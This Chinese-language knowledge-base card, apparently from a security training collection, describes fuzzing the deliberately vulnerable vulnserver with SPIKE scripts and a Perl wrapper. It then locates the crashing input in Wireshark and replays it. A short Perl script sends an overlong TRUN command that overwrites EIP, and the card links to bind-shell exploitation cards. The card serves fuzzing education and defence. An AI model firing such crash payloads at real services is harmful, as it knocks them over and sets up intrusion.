---
id: code-analysis-dynamic-fuzzing-spike-multi-command-wrapper-banner-crash-replay
title: SPIKE 多命令网络服务自动化 fuzz：按命令连续编号生成 .spk 脚本 + Perl wrapper 顺序调 generic_send_tcp（连接失败即停）并用 SKIPFILE 续跑；崩溃后靠 Wireshark 从后往前找最后一条欢迎横幅 / Follow TCP Stream 定位输入，再用 socket 脚本重放确认 EIP 被覆盖
type: scenario
domain: code-analysis
path: code-analysis/dynamic/fuzzing
technique: spike-multi-command-wrapper-banner-crash-replay
tags:
- fuzzing
- spike
- generic_send_tcp
- network
- tcp
- wrapper
- crash
- triage
- wireshark
- methodology
cve: []
severity: low
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1436
  verified_at: '2026-12-20T18:44:15+08:00'
  notes: 已对照原文与 7 张图核对：.spk 连续编号编排、fuzzer.pl wrapper（连接失败非零即停 + SKIPFILE 续跑）、Wireshark 从后往前找 Welcome 横幅划界 + Follow TCP Stream 定位、IO::Socket 重放与 EIP=41414141 均与原文一致；PoC 为原文脚本整理，未实测
url: /docs/code-analysis/dynamic/fuzzing/code-analysis-dynamic-fuzzing-spike-multi-command-wrapper-banner-crash-replay/
draft: false
kb_aliases:
- SPIKE fuzzer 自动化
- 多 .spk 脚本 wrapper
- generic_send_tcp 循环
- fuzzer.pl
- SKIPFILE 续跑
- Wireshark 欢迎横幅 定位崩溃
- Follow TCP Stream 崩溃输入
- 服务端 banner 划界崩溃会话
---

## 一句话结论

对支持多条文本命令的 TCP 服务（原文以教学用 vulnserver 为例）做黑盒模糊测试时，可以「每条命令一个 SPIKE .spk 脚本 + 一个 Perl wrapper 顺序调用 generic_send_tcp」来自动化：脚本用连续数字前缀命名固定执行顺序并 `printf` 当前命令/文件名；wrapper 在 generic_send_tcp 连接失败（服务被打崩）时非零返回并停止，还能用 SKIPFILE 跳过已跑过的脚本续跑；崩溃后靠「终端最后一条欢迎横幅的位置 + Wireshark 从后往前搜 Welcome 并 Follow TCP Stream」定位崩溃输入，再用一个小 socket 脚本重放，调试器确认 EIP=41414141。

## 原理

- SPIKE 的 `generic_send_tcp` 一次只吃一个 `.spk` 脚本、对一条命令的一个变量做 fuzz；真实服务往往有多条命令（vulnserver 的 HELP/STATS/RTIME/TRUN/GMON…），要逐条命令跑就需要一个能循环、且能「在目标崩了之后自己停下」的外层。
- **脚本编排**：每条命令一个独立 `.spk`，文件名用连续数字前缀（`00help.spk`、`01stats.spk` … `13exit.spk`）保证 glob 顺序固定，也方便看出 fuzz 停在哪条命令。脚本内：`printf("HELP 00help.spk : ")` 把命令与文件名打到终端；`s_readline()` 打印服务端横幅；`s_string("HELP ")` 发静态前缀；`s_string_variable("COMMAND")` 发变异串。
- **wrapper 的停止条件**：目标崩溃、socket 关闭后，generic_send_tcp 后续发送都会失败；前提是先按 SPIKE「要求和系统设置」修改源码，使发送失败时非零返回。Perl 的 `system()` 拿到非零 → wrapper 打印 `Stopped processing file 05trun.spk` 并退出。这个「连不上」就是免费的崩溃信号。
- **续跑**：wrapper 每次都按相同顺序读 `*.spk`；传入 SKIPFILE 参数（计数递减、为 0 后才开始跑）即可跳过前 N 个已 fuzz 过的脚本，从上次中断处继续。
- **定位崩溃输入（横幅划界）**：面向行的文本服务每连接先发 banner（`Welcome to Vulnerable Server! Enter HELP for help.`），横幅是该会话仍存活的标记。终端里最后一条横幅出现在哪个 `Fuzzing Variable 0:N` 之后，就指明是哪个变异串把服务打崩；Wireshark 里 Edit → Find Packet，Direction=Up、String `Welcome`，从最后一个包往前搜，命中最后一个还收到横幅的会话，Follow TCP Stream 就能看到客户端流里的崩溃命令 + 载荷（`TRUN /.:/` 后跟 5000 个 A）。切到服务端流向可见横幅之后没有任何回复（本例服务端流只有 51 字节），进一步佐证这就是崩溃包。
- **重放确认**：把 TCP 流另存为文件 → `sed 's/A//g'` 看非 A 内容（只剩 `TRUN /.:/`）→ `wc -m` 数长度（5009 = 9 字节前缀 + 5000 个 A）→ 写 IO::Socket 脚本发 `"TRUN /.:/" . "A" x 5000`，调试器里 `Access violation when executing [41414141]`、EIP=41414141、栈上全是 41414141。
- **为什么横幅法可行**：black-box 场景下没有覆盖率反馈，banner 是唯一的「会话还活着」信号；配合调试器和流回放，可把崩溃归因到具体脚本与具体变异串，且不用改目标。

## 触发条件

- 目标是可以反复重启、无需认证的文本行/TCP 服务（原文为 vulnserver.exe，默认 9999 端口），且能列出支持的命令。
- 每条命令的参数可单独写成 SPIKE 脚本（静态前缀 + 一个变异变量）。
- generic_send_tcp 已按原文要求修改：发送失败时以非零返回，wrapper 才能靠 `system()` 返回值停机。
- 有 Wireshark 抓包和调试器（OllyDbg）看横幅、流与 EIP。
- 仅限授权测试与自有实验环境（教学靶机）。

## 利用步骤

1. 列命令：`nc <ip> 9999` 发 `HELP`，得到命令表（HELP、STATS [stat_value]、RTIME、LTIME、SRUN、TRUN、GMON、GDOG、KSTET、GTER、HTER、LTER、KSTAN、EXIT）。
2. 每条命令写一个 `.spk`（`printf` 打命令与文件名；`s_readline()`；`s_string("CMD ")`；`s_string_variable("COMMAND")`），按 `00`–`13` 连续编号，放同一目录。
3. 写 `fuzzer.pl` wrapper（见 PoC），`chmod +x`，确认 `generic_send_tcp` 路径。
4. 调试器里重启目标 + Wireshark 开始抓包；运行 `./fuzzer.pl <ip> 9999 0 0 0`。
5. 等终端出现 `Couldn't tcp connect to target` / `Stopped processing file 05trun.spk`；向上翻找最后一条 `line read=Welcome to Vulnerable Server!...` 出现在 `Fuzzing Variable 0:1` 之后。
6. Wireshark：Edit → Find Packet → String `Welcome`、Direction `Up`，从后往前找；对命中的包 Follow TCP Stream，看到 `TRUN /.:/` + 长串 A；服务端流无回复。
7. 另存 TCP 流为 `/tmp/trun-data.txt`；`sed 's/A//g' /tmp/trun-data.txt` 得 `TRUN /.:/`，`wc -m` 得 9；整文件 `wc -m` 得 5009。
8. 用 `trun.pl`（见 PoC）重放；调试器确认 `Access violation when executing [41414141]`、EIP=41414141。
9. 重启目标，`./fuzzer.pl <ip> 9999 6 0 0`（SKIPFILE=6）从 `06gmon.spk` 续跑；重复 5–8，得 `GMON /.:/` + 5000 个 A 同样崩溃（EIP=41414141）。
10. 对其余命令继续用 SKIPFILE 续跑，直到 `13exit.spk` 跑完。

## PoC

`.spk` 模板（`00help.spk`；其余命令照抄换命令名与文件名）：

```text
printf("HELP 00help.spk : "); //print to terminal command and filename
s_readline(); //print received line from server
s_string("HELP "); // send "HELP " to program
s_string_variable("COMMAND"); //send fuzzed string
```

`fuzzer.pl`（顺序跑目录下全部 `.spk`，连接失败即停，SKIPFILE 跳过已跑脚本）：

```perl
#!/usr/bin/perl
# Simple wrapper to run multiple .spk files using generic_send_tcp
$spikese = '/pentest/fuzzers/spike/generic_send_tcp';
if ($ARGV[4] eq '') {
die("Usage: $0 IP_ADDRESS PORT SKIPFILE SKIPVAR SKIPSTR\n\n");
}
$skipfiles = $ARGV[2];
@files = <*.spk>;
foreach $file (@files) {
if (! $skipfiles) {
if (system("$spikese $ARGV[0] $ARGV[1] $file $ARGV[3] $ARGV[4]") ) {
print "Stopped processing file $file\n";
exit(0);
}
} else {
$skipfiles--;
}
}
```

```text
./fuzzer.pl 192.168.56.101 9999 0 0 0     # 从头按顺序跑
./fuzzer.pl 192.168.56.101 9999 6 0 0     # SKIPFILE=6，从 06gmon.spk 续跑
```

终端定位崩溃（原文输出节选）：

```text
Fuzzing Variable 0:201
TRUN 05trun.spk : Variablesize= 5000
Fuzzing Variable 0:202
Couldn't tcp connect to target
Stopped processing file 05trun.spk
```

Wireshark Follow TCP Stream（客户端流）：

```text
Welcome to Vulnerable Server! Enter HELP for help.
TRUN /.:/AAAAAAAAAAAAAAAAAAAAAAAA...（5000 个 A）
```

重放脚本 `trun.pl`（GMON 同理，把 `TRUN` 换成 `GMON` 存为 `gmon.pl`）：

```perl
#!/usr/bin/perl
use IO::Socket;
if ($ARGV[1] eq '') {
die("Usage: $0 IP_ADDRESS PORT\n\n");
}
$baddata = "TRUN /.:/";
$baddata .= "A" x 5000;
$socket = IO::Socket::INET->new(
Proto => "tcp",
PeerAddr => "$ARGV[0]",
PeerPort => "$ARGV[1]"
) or die "Cannot connect to $ARGV[0]:$ARGV[1]";
$socket->recv($serverdata, 1024);
print "$serverdata";
$socket->send($baddata);
```

说明：PoC 为原文脚本整理，未在本环境执行；原文截图显示 OllyDbg 中 EIP=41414141、`Access violation when executing [41414141]`，栈上为 41414141 串。

## 变体与关联

- 同目标的利用端（已验证卡）：[[binary-pwn-stack-vulnserver-trun-eip-jmp-esp-bind-shell]]（TRUN 偏移 2002 → essfunc.dll `jmp esp` → bind shell）、[[binary-pwn-stack-win32-seh-shortjump-egghunter-gmon]]（GMON SEH + egghunter）、[[binary-pwn-stack-win32-short-buffer-egghunter-second-stage-other-commands]]。
- 同类黑盒网络 fuzz 工作流：[[code-analysis-dynamic-fuzzing-mutiny-radamsa-network-pcap-mutation-workflow]]（抓 PCAP 作模板 → Radamsa 变异重放 → backtrace.log/末包定位崩溃）；其他网络 fuzz 工具卡：[[code-analysis-dynamic-fuzzing-boofuzz-mutation-single-primitive-maxdepth-group]]、[[code-analysis-dynamic-fuzzing-peach-dns-protocol-pit-modeling]]。
- 变体：不用横幅时也可以在调试器直接看崩溃、或用 socket 探测端口是否还活着；协议带长度/校验字段时需按字段定制 `.spk`；二进制协议可改用 PCAP 变异类流程（Mutiny/Radamsa）。
- 限制：原文只用于教学靶机；EIP=41414141 只是崩溃原语，进一步利用取决于偏移/跳板/缓解（见上述已验证卡）。

## 检测与防御

- 本卡为漏洞挖掘方法学。防御方：文本协议服务对所有命令参数做长度/边界校验（TRUN/GMON 类不做校验就会被这类 fuzz 打崩）；进程崩溃自动重启并上报；管理端口不暴露公网；对同一来源短时间内向同一端口发送大量超长/异常行（如 9999 端口 5000+ 字节单行、`TRUN /.:/` 等 fuzz 模式）做 IDS 告警。
- 检测：服务进程反复 Access violation/退出；抓包中出现大量重复 banner + 超长同字符行；调试器附加到服务进程等。
